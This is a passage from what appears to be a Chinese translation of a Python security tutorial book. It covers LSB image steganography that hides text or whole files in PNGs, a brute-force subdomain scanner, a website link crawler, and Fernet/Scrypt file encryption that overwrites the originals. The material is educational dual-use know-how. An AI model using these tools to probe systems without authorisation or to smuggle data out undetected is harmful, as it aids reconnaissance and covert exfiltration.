                # least significant blue pixel bit
                pixel[2] = int(b[:-1] + binary_secret_data[data_index], 2)
                data_index += 1
            # if data is encoded, just break out of the loop
            if data_index >= data_len:
                break
    return image
```

以下是 `encode()` 函数的功能说明：

- 使用 `cv2.imread()` 函数读取图像。
- 计算可用于编码数据的最大字节数。
- 检查我们是否能将所有数据编码到图像中。
- 添加停止标准，这将作为解码器在看到此标记时停止解码的指示器（你可以实现一个更好、更高效的标准）。
- 最后，它修改每个像素的最后一位，并将其替换为数据位。

## 从图像中提取文本

现在是解码器函数：

```
def decode(image_name):
    print("[+] Decoding...")
    # read the image
    image = cv2.imread(image_name)
    binary_data = ""
    for row in image:
        for pixel in row:
            r, g, b = to_bin(pixel)
            binary_data += r[-1]
            binary_data += g[-1]
            binary_data += b[-1]
    # split by 8-bits
    all_bytes = [ binary_data[i: i+8] for i in range(0, len(binary_data), 8) ]
    # convert from bits to characters
    decoded_data = ""
    for byte in all_bytes:
        decoded_data += chr(int(byte, 2))
        if decoded_data[-5:] == "=====":
            break
    return decoded_data[:-5]
```

我们读取图像，然后获取每个图像像素的最后一位。之后，我们持续解码，直到看到我们在编码时使用的停止标准。

让我们使用这些函数：

```
if __name__ == "__main__":
    input_image = "image.PNG"
    output_image = "encoded_image.PNG"
    secret_data = "This is a top secret message."
    # encode the data into the image
    encoded_image = encode(image_name=input_image,
                           secret_data=secret_data)
    # save the output image (encoded image)
    cv2.imwrite(output_image, encoded_image)
    # decode the secret data from the image
    decoded_data = decode(output_image)
    print("[+] Decoded data:", decoded_data)
```

我这里有一个示例 [PNG 图像](https://example.com)；你可以使用任何你想要的图片。只需确保它是 [无损压缩](https://example.com) 的图像格式，如 PNG，正如之前讨论的那样。

上述代码将获取 `image.PNG` 图像并将 `secret_data` 字符串编码到其中，然后将其保存为 `encoded_image.PNG`。之后，我们使用 `decode()` 函数加载新图像并解码其中的隐藏消息。

执行脚本后，它将生成另一个文件 "encoded_image.PNG"，该文件看起来与原图完全相同，但其中编码了秘密数据。以下是输出结果：

```
[*] Maximum bytes to encode: 125028
[*] Encoding data...
[+] Decoding...
[+] Decoded data: This is a top secret message.
```

因此，在这张特定图像上，我们可以解码大约 122KB（125028 字节）的数据。这个数值会因图像的分辨率大小而异。

## 在图像中隐藏文件

在本节中，我们将制作另一个比之前更高级的脚本，它具有以下附加功能：

- 上面的代码只隐藏文本数据，因此我们将添加隐藏任何二进制数据类型的能力，例如音频文件、PDF 文档，甚至是图像！
- 如果我们要隐藏的数据大于图像的八分之一，我们就无法隐藏它！因此，我们增加了将两个、三个或四个最低有效位隐藏到图像中的可能性。

首先，像之前一样导入必要的库和 `to_bin()` 函数：

```
import cv2
import numpy as np
import os

def to_bin(data):
    """Convert `data` to binary format as string"""
    if isinstance(data, str):
        return ''.join([ format(ord(i), "08b") for i in data ])
    elif isinstance(data, bytes):
        return ''.join([ format(i, "08b") for i in data ])
    elif isinstance(data, np.ndarray):
        return [ format(i, "08b") for i in data ]
    elif isinstance(data, int) or isinstance(data, np.uint8):
        return format(data, "08b")
    else:
        raise TypeError("Type not supported.")
```

现在让我们创建新的 `encode()` 函数：

```
def encode(image_name, secret_data, n_bits=2):
    # read the image
    image = cv2.imread(image_name)
    # maximum bytes to encode
    n_bytes = image.shape[0] * image.shape[1] * 3 * n_bits // 8
    print("[*] Maximum bytes to encode:", n_bytes)
    print("[*] Data size:", len(secret_data))
    if len(secret_data) > n_bytes:
        raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
    print("[*] Encoding data...")
    # add stopping criteria
    if isinstance(secret_data, str):
        secret_data += "====="
    elif isinstance(secret_data, bytes):
        secret_data += b"====="
    data_index = 0
    # convert data to binary
    binary_secret_data = to_bin(secret_data)
    # size of data to hide
    data_len = len(binary_secret_data)
    for bit in range(1, n_bits+1):
        for row in image:
            for pixel in row:
                # convert RGB values to binary format
                r, g, b = to_bin(pixel)
```

# 仅当仍有数据需要存储时才修改最低有效位
if data_index < data_len:
    if bit == 1:
        # 最低有效红色像素位
        pixel[0] = int(r[:-bit] + binary_secret_data[data_index], 2)
    elif bit > 1:
        # 用数据位替换红色像素的`bit`个最低有效位
        pixel[0] = int(r[:-bit] + binary_secret_data[data_index] + r[-bit+1:], 2)
    data_index += 1

if data_index < data_len:
    if bit == 1:
        # 最低有效绿色像素位
        pixel[1] = int(g[:-bit] + binary_secret_data[data_index], 2)
    elif bit > 1:
        # 用数据位替换绿色像素的`bit`个最低有效位
        pixel[1] = int(g[:-bit] + binary_secret_data[data_index] + g[-bit+1:], 2)
    data_index += 1

if data_index < data_len:
    if bit == 1:
        # 最低有效蓝色像素位
        pixel[2] = int(b[:-bit] + binary_secret_data[data_index], 2)
    elif bit > 1:
        # 用数据位替换蓝色像素的`bit`个最低有效位
        pixel[2] = int(b[:-bit] + binary_secret_data[data_index] + b[-bit+1:], 2)
    data_index += 1

# 如果数据已编码完成，则跳出循环
if data_index >= data_len:
    break
return image

这次，`secret_data`可以是`str`（隐藏文本）或`bytes`（隐藏任何二进制数据）。

除此之外，我们用另一个`for`循环包裹编码过程，该循环迭代`n_bits`次。默认的`n_bits`参数设置为2，意味着我们在每个像素的两个最低有效位中编码数据，并且我们将通过命令行参数传递给这个参数。它可以低至1（不会编码太多数据）或高至6，但生成的图像会有所不同，并且看起来会有些噪点。

对于解码部分，与之前相同，但我们添加了`in_bytes`布尔参数来指示是否为二进制数据。如果是，那么我们使用`bytearray()`而不是普通字符串来构建解码后的数据：

```python
def decode(image_name, n_bits=1, in_bytes=False):
    print("[+] Decoding...")
    # read the image
    image = cv2.imread(image_name)
    binary_data = ""
    for bit in range(1, n_bits+1):
        for row in image:
            for pixel in row:
                r, g, b = to_bin(pixel)
                binary_data += r[-bit]
                binary_data += g[-bit]
                binary_data += b[-bit]
    # split by 8-bits
    all_bytes = [ binary_data[i: i+8] for i in range(0, len(binary_data), 8) ]
    # convert from bits to characters
    if in_bytes:
        # if the data we'll decode is binary data,
        # we initialize bytearray instead of string
        decoded_data = bytearray()
        for byte in all_bytes:
            # append the data after converting from binary
            decoded_data.append(int(byte, 2))
            if decoded_data[-5:] == b"=====":
                # exit out of the loop if we find the stopping criteria
                break
    else:
        decoded_data = ""
        for byte in all_bytes:
            decoded_data += chr(int(byte, 2))
            if decoded_data[-5:] == "=====":
                break
    return decoded_data[:-5]
```

接下来，我们使用`argparse`模块解析命令行参数，并将其传递给`encode()`和`decode()`函数：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Steganography encoder/decoder, this Python scripts encode data within images.")
    parser.add_argument("-t", "--text", help="The text data to encode into the image, this only should be specified for encoding")
    parser.add_argument("-f", "--file", help="The file to hide into the image, this only should be specified while encoding")
    parser.add_argument("-e", "--encode", help="Encode the following image")
    parser.add_argument("-d", "--decode", help="Decode the following image")
    parser.add_argument("-b", "--n-bits", help="The number of least significant bits of the image to encode", type=int, default=2)
    # parse the args
    args = parser.parse_args()
    if args.encode:
        # if the encode argument is specified
        if args.text:
            secret_data = args.text
        elif args.file:
            with open(args.file, "rb") as f:
                secret_data = f.read()
        input_image = args.encode
        # split the absolute path and the file
        path, file = os.path.split(input_image)
        # split the filename and the image extension
        filename, ext = file.split(".")
        output_image = os.path.join(path, f"{filename}_encoded.{ext}")
        # encode the data into the image
        encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
        # save the output image (encoded image)
        cv2.imwrite(output_image, encoded_image)
        print("[+] Saved encoded image.")
    if args.decode:
        input_image = args.decode
        if args.file:
            # decode the secret data from the image and write it to file
            decoded_data = decode(input_image, n_bits=args.n_bits,
                in_bytes=True)
            with open(args.file, "wb") as f:
                f.write(decoded_data)
            print(f"[+] File decoded, {args.file} is saved successfully.")
        else:
            # decode the secret data from the image and print it in the console
            decoded_data = decode(input_image, n_bits=args.n_bits)
            print("[+] Decoded data:", decoded_data)
```

**注意：** 你随时可以在这里查看[完整代码](https://example.com)。

这里我们添加了五个参数来传递：

- `-t` 或 `--text`：如果我们想将文本编码到图像中，那么这就是我们传递的参数。
- `-f` 或 `--file`：如果我们想编码文件而不是文本，我们传递这个参数以及文件路径。
- `-e` 或 `--encode`：我们想要隐藏数据的图像。
- `-d` 或 `--decode`：我们想要从中提取数据的图像。
- `-b` 或 `--n-bits`：要使用的最低有效位数。如果你的数据量较大，请确保增加此参数。我不建议设置高于4，因为图像会看起来很糟糕，并且明显能看出图像出了问题。

## 运行代码

让我们运行我们的代码。现在我有和之前一样的图像（`image.PNG`）：

![](img/ce56e3401d1cf59e9d69052094d3d98b_138_0.png)

让我们尝试将`data.csv`文件隐藏到其中：

```
$ python steganography_advanced.py -e image.PNG -f data.csv -b 1
```

我们使用`-e`参数传递图像，使用`-f`参数传递我们想要隐藏的文件。我还指定了最低有效位数为一。不幸的是，看看输出：

```
[*] Maximum bytes to encode: 125028
[*] Data size: 370758
Traceback (most recent call last):
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography_advanced.py", line 135, in <module>
    encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography_advanced.py", line 27, in encode
    raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
ValueError: [!] Insufficient bytes (370758), need bigger image or less data.
```

这个错误是完全预料之中的，因为仅使用每个像素值的一个位不足以隐藏整个363KB的文件。因此，让我们增加位数（-b参数）：

```
$ python steganography_advanced.py -e image.PNG -f data.csv -b 2
```

```
[*] Maximum bytes to encode: 250057
[*] Data size: 370758
Traceback (most recent call last):
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography_advanced.py", line 135, in <module>
    encoded_image = encode(image_name=input_image,
    secret_data=secret_data, n_bits=args.n_bits)
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography_advanced.py", line 27, in encode
    raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
ValueError: [!] Insufficient bytes (370758), need bigger image or less data.
```

两个位仍然不够。最大可编码字节数是250KB，而我们需要大约370KB。增加到3：

```
$ python steganography_advanced.py -e image.PNG -f data.csv -b 3
```

```
[*] Maximum bytes to encode: 375086
[*] Data size: 370758
```

## 结论

太棒了！你刚刚学会了如何在Python中独立实现隐写术！

你可能已经注意到，只有当最低有效位（`-b`参数）的数量较少（例如一或二）时，生成的图像才会与原始图像看起来完全相同。因此，当任何人看到这张图像时，他们将无法检测到其中是否隐藏了数据。

如果你想隐藏的数据量很大，那么请确保使用高分辨率图像，而不是将`-b`参数增加到大于4的数字，因为这会非常明显地暴露出图像存在问题。

此外，如果你熟悉Linux命令，你也可以使用[标准Linux命令执行隐写术](https://www.hackingarticles.in/steganography-using-standard-linux-commands/)。

以下是一些你可以尝试的想法和挑战：

- 在将数据编码到图像之前，先[加密数据](https://www.hackingarticles.in/encrypting-data-using-python/)（这在隐写术中经常使用）。
- 尝试不同的图像和数据格式。
- 将大量数据编码到视频中，而不是图像中（你可以使用OpenCV来实现，因为视频只是一系列照片的序列）。

## 项目 18：用Python制作子域名扫描器

学习如何构建一个Python脚本，使用requests库扫描给定域名的子域名。

查找特定网站的子域名可以让你探索其完整的域名基础设施。对于道德黑客来说，在渗透测试的信息收集阶段，构建这样的工具非常方便。

手动搜索子域名将花费大量时间。幸运的是，我们不必这样做，在本教程中，我们将使用requests库在Python中构建一个子域名扫描器。让我们开始吧！

让我们安装它：

```
pip3 install requests
```

我们将在这里使用的方法是暴力破解，换句话说，我们将测试该特定域名的所有常见子域名名称，每当我们从服务器收到响应时，这就是子域名存在的指示器。

打开一个新的Python文件并跟随操作，让我们使用google.com进行演示，我使用它是因为google有很多子域名：

```
import requests

# 要扫描子域名的域名
domain = "google.com"
```

现在我们需要一个大的子域名列表来进行扫描，我使用了一个包含100个子域名的列表仅用于演示，但在现实世界中，如果你想真正发现所有子域名，你需要使用更大的列表，查看这个包含多达10K个子域名的github仓库。

我在当前目录中有一个文件"subdomains.txt"，请确保你也有（从这个仓库中获取你选择的列表）：

```
# 读取所有子域名
file = open("subdomains.txt")
# 读取所有内容
content = file.read()
# 按换行符分割
subdomains = content.splitlines()
```

现在`subdomains`列表包含了我们想要测试的子域名，让我们进行暴力破解：

```
# 已发现的子域名列表
discovered_subdomains = []
for subdomain in subdomains:
    # 构建URL
    url = f"http://{subdomain}.{domain}"
    try:
        # 如果这引发一个错误，意味着子域名不存在
        requests.get(url)
    except requests.ConnectionError:
        # 如果子域名不存在，就跳过，不打印任何内容
        pass
    else:
        print("[+] 发现的子域名:", url)
        # 将发现的子域名添加到我们的列表中
        discovered_subdomains.append(url)
```

首先，我们构建适合发送请求的URL，然后我们使用requests.get()函数从服务器获取HTTP响应，每当服务器没有响应时，这将引发ConnectionError异常，这就是为什么我们将其包装在try/except块中。

当异常没有被引发时，那么子域名就存在。让我们将所有发现的子域名写入一个文件：

```
# 将发现的子域名保存到文件中
with open("discovered_subdomains.txt", "w") as f:
    for subdomain in discovered_subdomains:
        print(subdomain, file=f)
```

这是我运行脚本时的部分结果：

![](img/ce56e3401d1cf59e9d69052094d3d98b_145_0.png)

完成后，你会看到一个新文件`discovered_subdomains.txt`出现，其中包含所有发现的子域名！

你会注意到当你运行脚本时速度相当慢，特别是当你使用较长的列表时，因为它使用单线程进行扫描。然而，如果你想加速扫描过程，你可以[使用多线程](https://example.com)进行扫描，我已经写了一个，可以在这里查看[这里](https://example.com)。

好了，我们完成了，现在你知道如何发现任何你想要的网站的子域名了！

## 项目 19：用Python提取所有网站链接

构建一个爬虫，使用requests、requests_html和beautiful soup在Python中提取网站的所有内部和外部链接。

提取网页的所有链接是网络爬虫中的常见任务。它对于构建高级爬虫很有用，这些爬虫可以爬取某个网站的每个页面以提取数据。它也可以用于SEO诊断过程，甚至渗透测试人员的信息收集阶段。

在本教程中，你将学习如何仅使用[requests](https://requests.readthedocs.io/)和[BeautifulSoup](https://www.crummy.com/software/BeautifulSoup/)库，从零开始在Python中构建一个链接提取工具。

请注意，市面上有很多链接提取器，例如Sitechecker的[Link Extractor](https://www.sitechecker.pro/link-extractor/)。本教程的目标是使用Python编程语言自己构建一个。

让我们安装依赖项：

```
pip3 install requests bs4 colorama
```

我们将使用requests来方便地发出HTTP请求，BeautifulSoup来解析HTML，以及colorama来[更改文本颜色](https://pypi.org/project/colorama/)。

打开一个新的Python文件并跟随操作。让我们导入我们需要的模块：

```
import requests
from urllib.parse import urlparse, urljoin
from bs4 import BeautifulSoup
import colorama
```

我们将只使用colorama在打印时使用不同的颜色，以区分内部和外部链接：

```
# 初始化colorama模块
colorama.init()
GREEN = colorama.Fore.GREEN
GRAY = colorama.Fore.LIGHTBLACK_EX
RESET = colorama.Fore.RESET
YELLOW = colorama.Fore.YELLOW
```

我们需要两个全局变量，一个用于网站的所有内部链接，另一个用于所有外部链接：

```
# 初始化链接集合（唯一链接）
internal_urls = set()
external_urls = set()
```

- 内部链接是指向同一网站其他页面的URL。
- 外部链接是指向其他网站的URL。

由于并非所有锚点标签（<a>标签）中的链接都是有效的（我对此进行了实验），有些是指向网站特定部分的链接，有些是javascript，所以让我们编写一个函数来验证URL：

```
def is_valid(url):
    """
    检查`url`是否是有效的URL。
    """
    parsed = urlparse(url)
    return bool(parsed.netloc) and bool(parsed.scheme)
```

这将确保有一个适当的方案（协议，例如http或https）和域名

名称存在于URL中。

现在让我们构建一个函数来返回网页的所有有效URL：

```python
def get_all_website_links(url):
    """
    Returns all URLs that is found on `url` in which it belongs to the same website
    """
    # all URLs of `url`
    urls = set()
    # domain name of the URL without the protocol
    domain_name = urlparse(url).netloc
    soup = BeautifulSoup(requests.get(url).content, "html.parser")
```

首先，我初始化了urls集合变量；这里我使用了Python集合，因为我们不希望有重复的链接。

其次，我从URL中提取了域名。我们需要用它来检查我们抓取的链接是外部链接还是内部链接。

第三，我下载了网页的HTML内容，并用一个`soup`对象包装它，以方便HTML解析。

让我们获取所有HTML的a标签（包含网页所有链接的锚点标签）：

```python
for a_tag in soup.findAll("a"):
    href = a_tag.attrs.get("href")
    if href == "" or href is None:
        # href empty tag
        continue
```

所以我们获取href属性并检查其中是否有内容。否则，我们直接继续处理下一个链接。

由于并非所有链接都是绝对路径，我们需要将相对URL与其域名连接起来（例如，当href是"/search"而url是"google.com"时，结果将是"google.com/search"）：

```python
# join the URL if it's relative (not absolute link)
href = urljoin(url, href)
```

现在我们需要从URL中移除HTTP GET参数，因为这会导致集合中的冗余，以下代码处理了这个问题：

```python
parsed_href = urlparse(href)
# remove URL GET parameters, URL fragments, etc.
href = parsed_href.scheme + "://" + parsed_href.netloc + parsed_href.path
```

让我们完成这个函数：

```python
if not is_valid(href):
    # not a valid URL
    continue
if href in internal_urls:
    # already in the set
    continue
if domain_name not in href:
    # external link
    if href not in external_urls:
        print(f"{GRAY}[!] External link: {href}{RESET}")
        external_urls.add(href)
        continue
    print(f"{GREEN}[*] Internal link: {href}{RESET}")
    urls.add(href)
    internal_urls.add(href)
return urls
```

我们这里所做的检查是：

- 如果URL无效，则继续处理下一个链接。
- 如果URL已经在internal_urls集合中，我们也不需要它。
- 如果URL是外部链接，则以灰色打印它，并将其添加到我们的全局external_urls集合中，然后继续处理下一个链接。

最后，在所有检查之后，该URL将是一个内部链接，我们打印它并将其添加到我们的urls和internal_urls集合中。

上述函数只会抓取一个特定页面的链接，如果我们想提取整个网站的所有链接呢？让我们这样做：

```python
# number of urls visited so far will be stored here
total_urls_visited = 0

def crawl(url, max_urls=30):
    """
    Crawls a web page and extracts all links.
    You'll find all links in `external_urls` and `internal_urls` global set variables.
    params:
        max_urls (int): number of max urls to crawl, default is 30.
    """
    global total_urls_visited
    total_urls_visited += 1
    print(f"{YELLOW}[*] Crawling: {url}{RESET}")
    links = get_all_website_links(url)
    for link in links:
        if total_urls_visited > max_urls:
            break
        crawl(link, max_urls=max_urls)
```

这个函数会爬取网站，这意味着它获取第一页的所有链接，然后递归调用自身以跟踪之前提取的所有链接。然而，这可能会导致一些问题；程序会在大型网站（拥有许多链接）如google.com上卡住。因此，我添加了一个max_urls参数，以便在达到一定数量的URL检查后退出。

好了，让我们测试一下；确保你在有授权的网站上使用它。否则，我对你造成的任何伤害概不负责。

```python
if __name__ == "__main__":
    crawl("https://www.bbc.com")
    print("[+] Total Internal links:", len(internal_urls))
    print("[+] Total External links:", len(external_urls))
    print("[+] Total URLs:", len(external_urls) + len(internal_urls))
    print("[+] Total crawled URLs:", max_urls)
```

我正在这个网站上测试。然而，我强烈建议你不要这样做；这会导致大量请求并使Web服务器拥挤，并可能封锁你的IP地址。

以下是部分输出：

```
[*] Internal link: https://www.thepythoncode.com/article/get-youtube-data-python
[*] Internal link: https://www.thepythoncode.com/article/image-classification-keras-python
[*] Internal link: https://www.thepythoncode.com/article/access-wikipedia-python
[*] Internal link: https://www.thepythoncode.com/article/make-screen-recorder-python
[*] Internal link: https://www.thepythoncode.com/article/make-process-monitor-python
[*] Internal link: https://www.thepythoncode.com/article/control-keyboard-python
[*] Internal link: https://www.thepythoncode.com/article/get-hardware-system-information-python
[*] Internal link: https://www.thepythoncode.com/article/send-receive-files-using-sockets-python
[*] Internal link: https://www.thepythoncode.com/article/build-spam-classifier-keras-python
[*] Internal link: https://www.thepythoncode.com/article/make-bot-fbchat-python
[!] External link: https://pypi.org/project/requests/
[!] External link: https://github.com/x4nth055/pythoncode-tutorials/tree/master/web-scraping/yout
[!] External link: https://github.com/boppreh/keyboard
[!] External link: https://github.com/x4nth055/pythoncode-tutorials/tree/master/general/keyboard-
```

爬取完成后，它将打印提取和爬取的总链接数：

```
[+] Total Internal links: 90
[+] Total External links: 137
[+] Total URLs: 227
[+] Total crawled URLs: 30
```

很棒，对吧？我希望本教程对你有益，能激励你使用Python构建此类工具。

有些网站使用JavaScript加载大部分内容。因此，我们需要改用[requests_html](https://pypi.org/project/requests-html/)库，它使我们能够使用[Chromium](https://pypi.org/project/pyppeteer/)执行Javascript；我已经为此编写了一个脚本，只需添加几行代码（因为[requests_html](https://pypi.org/project/requests-html/)与[requests](https://pypi.org/project/requests/)非常相似）。可以在这里查看[here](https://github.com/x4nth055/pythoncode-tutorials/tree/master/general/web-scraping/dynamic-web-scraping)。

在短时间内多次请求同一网站可能会导致网站封锁你的IP地址。在这种情况下，你需要为此类目的[使用代理服务器](https://www.thepythoncode.com/article/web-scraping-tutorial-for-beginners#proxy)。

如果你有兴趣抓取图像，请查看本教程：[如何在Python中从网页下载所有图像](https://www.thepythoncode.com/article/download-all-images-from-a-website-python)，或者如果你想提取HTML表格，请查看这个[教程](https://www.thepythoncode.com/article/extract-html-tables-in-python)。

我对代码做了一些修改，这样你就可以将输出URL保存到文件中，并从命令行参数传递URL。我强烈建议你查看[这里的完整代码](https://example.com)。

## 想了解更多关于网页抓取的知识？

最后，如果你想深入了解使用不同Python库（不仅仅是BeautifulSoup）进行网页抓取，以下课程对你绝对有价值：

- [使用Scrapy Splash Selenium进行现代Python网页抓取](https://example.com)。
- [Python中的网页抓取和API基础](https://example.com)。

## 项目20：在Python中加密和解密文件

使用cryptography库在Python中使用对称加密方案加密和解密文件。

加密是以一种只有授权方才能访问的方式编码信息的过程。它至关重要，因为它允许你安全地保护你不想让任何人看到或访问的数据。

在本教程中，你将学习如何使用Python使用[cryptography](https://example.com)库加密文件或任何字节对象（也包括字符串对象）。

我们将使用对称加密，这意味着用于加密数据的密钥同样可用于解密。市面上有许多加密算法。我们将要使用的库是基于[AES算法](https://en.wikipedia.org/wiki/Advanced_Encryption_Standard)构建的。

> 注意：理解加密与[哈希算法](https://en.wikipedia.org/wiki/Cryptographic_hash_function)之间的区别非常重要。在加密中，一旦拥有密钥，你就可以恢复原始数据；而在[哈希函数](https://en.wikipedia.org/wiki/Hash_function)中，你无法做到这一点；这就是为什么它们被称为单向加密。

目录：

- [生成密钥](#generating-the-key)
- [文本加密](#text-encryption)
- [文件加密](#file-encryption)
- [使用密码进行文件加密](#file-encryption-with-password)

**相关文章：** [如何在Python中提取和解密Chrome浏览器Cookie](https://www.thepythoncode.com/article/extract-and-decrypt-chrome-cookies-python)。

让我们从安装`cryptography`库开始：

```
pip3 install cryptography
```

打开一个新的Python文件，我们开始吧：

```
from cryptography.fernet import Fernet
```

## 生成密钥

Fernet是对称认证加密的一种实现；让我们从生成密钥并将其写入文件开始：

```
def write_key():
    """
    生成一个密钥并将其保存到文件中
    """
    key = Fernet.generate_key()
    with open("key.key", "wb") as key_file:
        key_file.write(key)
```

`Fernet.generate_key()`函数会生成一个新的Fernet密钥，你确实需要将其保存在安全的地方。如果丢失了密钥，你将无法再解密使用该密钥加密的数据。

由于这个密钥是唯一的，我们不会在每次加密任何内容时都生成密钥，因此我们需要一个函数来为我们加载该密钥：

```
def load_key():
    """
    从当前目录中名为`key.key`的文件加载密钥
    """
    return open("key.key", "rb").read()
```

## 文本加密

现在我们知道了如何生成、保存和加载密钥，让我们从加密字符串对象开始，以便让你先熟悉一下。

生成密钥并将其写入文件：

```
# 生成并写入一个新密钥
write_key()
```

让我们加载该密钥：

```
# 加载之前生成的密钥
key = load_key()
```

一些消息：

```
message = "some secret message".encode()
```

由于字符串在Python中的类型是`str`，我们需要对它们进行编码并转换为`bytes`以适合加密，`encode()`方法使用utf-8编解码器对该字符串进行编码。使用该密钥初始化`Fernet`类：

```
# 初始化Fernet类
f = Fernet(key)
```

加密消息：

```
# 加密消息
encrypted = f.encrypt(message)
```

`f.encrypt()`方法加密传递的数据。此加密的结果被称为"Fernet令牌"，具有强大的隐私性和真实性保证。

让我们看看它是什么样子：

```
# 打印它的样子
print(encrypted)
```

输出：

```
b'gAAAAABdjSdoqn4kx6XMw_fMx5YT2eaeBBCEue3N2FWHhlXjD6JXJc-0o-KVqcYxqWAIG-LVVI_1U='
```

解密它：

```
decrypted_encrypted = f.decrypt(encrypted)
print(decrypted_encrypted)
```

```
b'some secret message'
```

这确实是同一条消息。

`f.decrypt()`方法解密一个Fernet令牌。如果解密成功，它将返回原始明文作为结果，否则，它将引发异常。

**另请学习：** [如何在Python中加密和解密PDF文件](https://www.google.com)。

## 文件加密

现在你知道了如何基本加密字符串，让我们深入探讨文件加密；我们需要一个函数，给定文件名和密钥来加密文件：

```
def encrypt(filename, key):
    """
    给定一个文件名（str）和密钥（bytes），它加密文件并将其写入
    """
    f = Fernet(key)
```

使用给定的密钥初始化`Fernet`对象后，让我们先读取目标文件：

```
with open(filename, "rb") as file:
    # 读取所有文件数据
    file_data = file.read()
```

`file_data`包含文件的数据，加密它：

```
# 加密数据
encrypted_data = f.encrypt(file_data)
```

以相同的名称写入加密文件，因此它将覆盖原始文件（暂时不要在敏感信息上使用此功能，只在一些测试数据上尝试）：

```
# 写入加密文件
with open(filename, "wb") as file:
    file.write(encrypted_data)
```

好的，完成了。现在进入解密函数，过程相同，只是我们将在`Fernet`对象上使用`decrypt()`函数而不是`encrypt()`：

```
def decrypt(filename, key):
    """
    给定一个文件名（str）和密钥（bytes），它解密文件并将其写入
    """
    f = Fernet(key)
    with open(filename, "rb") as file:
        # 读取加密数据
        encrypted_data = file.read()
    # 解密数据
    decrypted_data = f.decrypt(encrypted_data)
    # 写入原始文件
    with open(filename, "wb") as file:
        file.write(decrypted_data)
```

让我们测试一下。我当前目录中有一个`data.csv`文件和一个密钥，如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_159_0.png)

这是一个完全可读的文件。要加密它，我们只需要调用我们刚刚编写的函数：

```
# 如果这是你第一次运行代码，请取消注释此行以生成密钥
# write_key()
# 加载密钥
key = load_key()
# 文件名
file = "data.csv"
# 加密它
encrypt(file, key)
```

一旦你执行此操作，你可能会看到文件大小增加了，并且它变得不可读；你甚至无法读取一个单词！

要将文件恢复到原始形式，只需调用`decrypt()`函数：

```
## 解密文件
decrypt(file, key)
```

就是这样！你会看到原始文件出现在之前加密文件的位置。

## 使用密码进行文件加密

与其随机生成密钥，如果我们能从密码生成密钥呢？嗯，为了做到这一点，我们可以使用为此目的设计的算法。

其中一种算法是[Scrypt](https://en.wikipedia.org/wiki/Scrypt)。它是一种基于密码的密钥派生函数，由Colin Percival于2009年创建，我们将使用它从密码生成密钥。

如果你想跟着做，创建一个新的Python文件并导入以下内容：

```
import cryptography
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.kdf.scrypt import Scrypt

import secrets
import base64
import getpass
```

首先，密钥派生函数需要在密码哈希之前添加随机位；这些位被称为[盐](https://realpython.com)，它有助于增强安全性并防止字典和暴力攻击。让我们使用`secrets`模块创建一个函数来生成它：

```
def generate_salt(size=16):
    """生成用于密钥派生的盐，
    `size`是要生成的盐的长度"""
    return secrets.token_bytes(size)
```

我们有一个关于[生成随机数据](https://realpython.com)的教程。如果你对上面的代码单元格不确定，请务必查看它。

接下来，让我们创建一个函数，从密码和盐派生密钥：

```
def derive_key(salt, password):
    """使用传递的`salt`从`password`派生密钥"""
    kdf = Scrypt(salt=salt, length=32, n=2**14, r=8, p=1)
    return kdf.derive(password.encode())
```

我们通过传递以下参数初始化Scrypt算法：

- `salt`。
- 密钥的所需`length`（本例中为32）。
- `n`：CPU/内存成本参数，必须大于1且是2的幂。
- `r`：块大小参数。
- `p`：并行化参数。

如[文档](https://cryptography.io)中所述，`n`、`r`和`p`可以调整Scrypt算法的计算和内存成本。[RFC 7914](https://tools.ietf.org/html/rfc7914)建议`r=8`，`p=1`，而[原始Scrypt论文](https://www.tarsnap.com/scrypt/scrypt.pdf)建议`n`对于交互式登录的最小值应为`2**14`，对于更敏感的情况应为`2**20`。

文件；你可以查看[文档](https://example.com)获取更多信息。

接下来，我们编写一个函数来加载之前生成的盐值：

```
def load_salt():
    # load salt from salt.salt file
    return open("salt.salt", "rb").read()
```

现在我们有了盐值生成和密钥派生函数，让我们编写核心函数，从密码生成密钥：

```
def generate_key(password, salt_size=16, load_existing_salt=False, save_salt=True):
    """
    Generates a key from a `password` and the salt.
    If `load_existing_salt` is True, it'll load the salt from a file
    in the current directory called "salt.salt".
    If `save_salt` is True, then it will generate a new salt
    and save it to "salt.salt"
    """
    if load_existing_salt:
        # load existing salt
        salt = load_salt()
    elif save_salt:
        # generate new salt and save it
        salt = generate_salt(salt_size)
        with open("salt.salt", "wb") as salt_file:
            salt_file.write(salt)
    # generate the key from the salt and the password
    derived_key = derive_key(salt, password)
    # encode it using Base 64 and return it
    return base64.urlsafe_b64encode(derived_key)
```

上述函数接受以下参数：

- `password`：用于生成密钥的密码字符串。
- `salt_size`：一个整数，表示要生成的盐值大小。
- `load_existing_salt`：一个布尔值，指示是否加载之前生成的盐值。
- `save_salt`：一个布尔值，指示是否保存生成的盐值。

在加载或生成新的盐值后，我们使用 `derive_key()` 函数从密码派生密钥，最后将密钥作为 Base64 编码的文本返回。

现在我们可以使用之前定义的同一个 `encrypt()` 函数：

```
def encrypt(filename, key):
    """
    Given a filename (str) and key (bytes), it encrypts the file and write it
    """
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read all file data
        file_data = file.read()
    # encrypt data
    encrypted_data = f.encrypt(file_data)
    # write the encrypted file
    with open(filename, "wb") as file:
        file.write(encrypted_data)
```

对于 `decrypt()` 函数，我们添加一个简单的 try-except 块来处理密码错误时的异常：

```
def decrypt(filename, key):
    """
    Given a filename (str) and key (bytes), it decrypts the file and write it
    """
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read the encrypted data
        encrypted_data = file.read()
    # decrypt data
    try:
        decrypted_data = f.decrypt(encrypted_data)
    except cryptography.fernet.InvalidToken:
        print("Invalid token, most likely the password is incorrect")
        return
    # write the original file
    with open(filename, "wb") as file:
        file.write(decrypted_data)
    print("File decrypted successfully")
```

